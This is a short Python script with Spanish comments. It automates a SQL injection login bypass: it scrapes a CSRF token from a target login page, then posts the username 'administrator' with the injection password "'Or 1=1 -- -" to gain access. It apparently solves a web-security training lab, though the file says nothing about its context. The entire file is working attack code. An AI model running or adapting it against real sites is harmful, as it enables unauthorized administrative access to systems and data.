import requests 
from bs4 import BeautifulSoup
import time 

class Peticiones:


    def __init__(self,url):

        self.__url=url
        self.__data={
        'username':'administrator',
        'password':"'Or 1=1 -- -",
        'csrf':"",
        }
        self.__secion = requests.Session()

    @property

    def url(self):
        return self.__url

    @property
    def secion(self):
        return self.__secion


    def __extraccionCSRF__(self):

#Obteniendo token csrf

        try:

            print("[*] Iniciando extraccion del token CSRF")
            respuesta = self.__secion.get(self.__url)
            respuesta.raise_for_status()
            analizando = BeautifulSoup(respuesta.text,"html.parser")
            tokencsrf=analizando.find("input",{"name":"csrf"})["value"]
            self.__data["csrf"]=tokencsrf
            print(f"Token CSRF encontrado:{self.__data['csrf']}")
            time.sleep(1)
            return self.__data

        except requests.exceptions.RequestException as e:
            print(f"Ocurrio un error al realizar la extraccion CSRF a {self.__url} : {e}")
            return None

    def realizarPeticion(self):

        datosCSRF = self.__extraccionCSRF__()

        if datosCSRF is None:
             print("Ocurrio un problema al ejecutar la funcion extraccion csrf")
             return None



        try:
            peticionpost = self.__secion.post(
            self.__url,
            data=datosCSRF,
            allow_redirects=False
           )
            return peticionpost


        except requests.exceptions.RequestException as e:

            print("Ocurrio un error al realizar el post")
 
            return None 




